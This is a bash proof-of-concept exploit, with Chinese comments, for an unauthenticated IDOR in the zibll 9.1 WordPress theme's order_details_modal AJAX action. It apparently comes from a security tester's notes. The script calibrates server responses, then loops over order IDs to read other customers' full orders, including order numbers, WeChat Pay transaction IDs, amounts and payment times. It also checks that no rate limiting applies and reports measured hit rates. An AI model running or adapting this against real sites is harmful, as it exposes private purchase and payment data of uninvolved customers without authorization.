#!/usr/bin/env bash
# WordPress + zibll 9.1：admin-ajax nopriv order_details_modal 匿名 IDOR —— 直接读他人完整订单
# 用法: H=https://<target> bash zibll_order_details_modal_idor.sh
# 只读：仅 POST 查询模态框，不注册、不下单、不改任何状态。抽样点值，禁止大范围整段扫描。
#
# 【重要】本条推翻旧结论：曾按小样本判为「仅 438B/426B 两态、只泄露订单是否存在」，
# 大样本实测证明约 1/3 的 order_id 会直接返回 3556B 级完整订单模态框（归属校验缺失）。

set -u
H="${H:-https://<target>}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
C=(--noproxy '*' -sk -m 20 -A "$UA")
EP="$H/wp-admin/admin-ajax.php"

echo '=== [0] 调度器基线：无 action ==='
curl "${C[@]}" -o b0.txt -w 'no-action            %{http_code} %{size_download}B\n' "$EP"
# 期望 400 / 1B "0"

echo '=== [1] 阴性对照：未注册 action ==='
curl "${C[@]}" -X POST --data 'action=zz_nonexistent_probe' -o b1.txt \
     -w 'unregistered action  %{http_code} %{size_download}B\n' "$EP"
cmp -s b0.txt b1.txt && echo '  => 与基线逐字节相同（定标：未注册 action = 400 + 1B "0"）'

echo '=== [2] 正控：已注册 nopriv action（heartbeat） ==='
curl "${C[@]}" -X POST --data 'action=heartbeat' -o b2.txt \
     -w 'heartbeat            %{http_code} %{size_download}B\n' "$EP"
head -c 120 b2.txt; echo
# 期望 200 + {"wp-auth-check":false,"server_time":...} ⇒ 200 业务体未被 WAF 统一伪造

echo '=== [3] 三态标定（缺参 / 不存在 / 他人已归属） ==='
post() { curl "${C[@]}" -X POST -H 'X-Requested-With: XMLHttpRequest' --data "$1" -o "$2" -w "$3 %{http_code} %{size_download}B\n" "$EP"; }
post 'action=order_details_modal'                    b_miss.txt 'missing order_id  '
post 'action=order_details_modal&order_id=999999'    b_nx.txt   'not-exist         '
post 'action=order_details_modal&order_id=1'         b_own.txt  'order_id=1        '
for f in b_miss.txt b_nx.txt b_own.txt; do
  printf '%-14s ' "$f"; sed -e 's/<[^>]*>//g' "$f" | tr -s ' \n' ' ' | head -c 130; echo
done
# 实测：缺参 / 不存在 = 200/426B「订单不存在」（逐字节同）
#       已归属他人 = 200/438B「您无权限查看此订单」
#       ⚠ 但 438B 不是普遍现象：大量 id 直接返回完整订单（见 [4]）

echo '=== [4] 主判据：点值抽样读他人完整订单（串行 ≥1.1s） ==='
for id in 7 13 17 23 61 146; do
  post "action=order_details_modal&order_id=$id" "b_id_$id.txt" "order_id=$id"
  sleep 1.1
done
# 判据：出现 2730~3556B 量级的响应体 = 命中完整模态框
# 实测 order_id=7 → 200/3556B，含商品名、实付金额、订单编号、支付方式、
#      微信支付单号（4200001...）、创建/支付时间、商品页链接

echo '=== [5] 数据泄露核对（决定性，别只看长度） ==='
for f in b_id_*.txt; do
  echo "--- $f"
  sed -e 's/<[^>]*>//g' "$f" | tr -s ' \n' ' ' | head -c 500; echo
done
# 期望命中：订单编号 / 支付单号 / 金额 / 商品名 / 支付时间

echo '=== [6] 无速率限制核查（抽样 20~30 发，统计三态分布） ==='
# 期望：全程零 429、零封禁；三态并存
#   426B = 不存在；438B = 存在但拒权；2730~3556B = 整单可读
# 实测 29..152 区间 124 发：整单 35 条 / 拒权 37 / 不存在 52

echo
echo '=== 判据与修复态 ==='
echo '  成立：任一 id 返回 >2000B 且正文含订单编号/支付单号 ⇒ 归属校验缺失（high）'
echo '  已修复：所有 id 恒 438B 或恒 404/403'
echo '  注意：438B 的样本不能反证已修复，必须抽足够多 id 且覆盖不同区间'